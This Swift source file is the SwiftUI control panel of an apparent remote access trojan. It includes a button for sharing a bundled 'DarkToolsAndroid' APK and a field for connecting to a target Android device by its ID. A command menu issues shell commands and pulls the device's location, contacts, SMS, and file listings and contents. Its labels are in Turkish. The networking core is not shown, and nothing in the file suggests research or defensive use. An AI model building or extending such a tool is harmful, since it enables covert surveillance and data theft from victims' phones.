// Sources/Remote/RemoteRatView.swift
import SwiftUI
import UIKit

struct RemoteRatView: View {
    @StateObject private var rat = RatCore()
    @State private var deviceId: String = ""
    @State private var command: String = "shell"
    @State private var args: String = "id"
    
    @State private var showShareSheet = false
    @State private var apkURL: URL?
    @State private var alertMsg: String?
    
    var body: some View {
        NavigationStack {
            VStack(spacing: 0) {
                // APK Paylasim Alani
                HStack {
                    Button {
                        shareAPK()
                    } label: {
                        HStack {
                            Image(systemName: "square.and.arrow.up")
                            Text("APK'yı Gönder")
                        }
                        .frame(maxWidth: .infinity)
                        .padding(.vertical, 8)
                        .background(Color.blue.opacity(0.1))
                        .cornerRadius(8)
                    }
                }
                .padding(.horizontal)
                .padding(.top, 8)

                // Connection Bar
                HStack {
                    TextField("Android ID (Örn: 9774d56...)", text: $deviceId)
                        .textFieldStyle(.roundedBorder)
                        .autocorrectionDisabled()
                        .textInputAutocapitalization(.never)
                    
                    Button(rat.isConnected ? "Kopar" : "Bağlan") {
                        if rat.isConnected {
                            rat.disconnect()
                        } else {
                            rat.connect(deviceId: deviceId)
                        }
                    }
                    .buttonStyle(.borderedProminent)
                    .tint(rat.isConnected ? .red : .green)
                }
                .padding()
                
                // Console Logs
                ScrollViewReader { proxy in
                    ScrollView {
                        LazyVStack(alignment: .leading, spacing: 4) {
                            ForEach(rat.logs) { log in
                                HStack(alignment: .top, spacing: 8) {
                                    Text(log.time, style: .time)
                                        .font(.system(.caption2, design: .monospaced))
                                        .foregroundStyle(.secondary)
                                    Text(log.text)
                                        .font(.system(.caption, design: .monospaced))
                                        .foregroundStyle(log.isOutgoing ? .green : .primary)
                                }
                                .id(log.id)
                            }
                        }
                        .padding()
                    }
                    .background(Color(.secondarySystemBackground))
                    .onChange(of: rat.logs.count) { _, _ in
                        if let last = rat.logs.last {
                            withAnimation {
                                proxy.scrollTo(last.id, anchor: .bottom)
                            }
                        }
                    }
                }
                
                // Command Input
                HStack {
                    Picker("", selection: $command) {
                        Text("shell").tag("shell")
                        Text("info").tag("info")
                        Text("location").tag("location")
                        Text("contacts").tag("contacts")
                        Text("sms").tag("sms")
                        Text("files_list").tag("files_list")
                        Text("files_read").tag("files_read")
                    }
                    .pickerStyle(.menu)
                    
                    TextField("Komut / Argüman (Örn: /sdcard/)", text: $args)
                        .textFieldStyle(.roundedBorder)
                        .autocorrectionDisabled()
                        .textInputAutocapitalization(.never)
                    
                    Button {
                        rat.sendCommand(action: command, args: args)
                    } label: {
                        Image(systemName: "paperplane.fill")
                    }
                    .disabled(!rat.isConnected)
                }
                .padding()
            }
            .navigationTitle("Remote Console")
            .navigationBarTitleDisplayMode(.inline)
            .sheet(isPresented: $showShareSheet) {
                if let url = apkURL {
                    ShareSheet(activityItems: [url])
                }
            }
            .alert("Bilgi", isPresented: Binding(get: { alertMsg != nil }, set: { if !$0 { alertMsg = nil } })) {
                Button("Tamam", role: .cancel) {}
            } message: {
                Text(alertMsg ?? "")
            }
        }
    }
    
    private func shareAPK() {
        if let url = Bundle.main.url(forResource: "DarkToolsAndroid", withExtension: "apk") {
            apkURL = url
            showShareSheet = true
        } else {
            alertMsg = "APK uygulama içinde bulunamadı. GitHub Actions'da Resources'a kopyalandığından emin olun."
        }
    }
}

// iOS Paylasim Menusu (UIActivityViewController)
struct ShareSheet: UIViewControllerRepresentable {
    let activityItems: [Any]
    
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: activityItems, applicationActivities: nil)
    }
    
    func updateUIViewController(_ uiViewController: UIActivityViewController, context: Context) {}
}
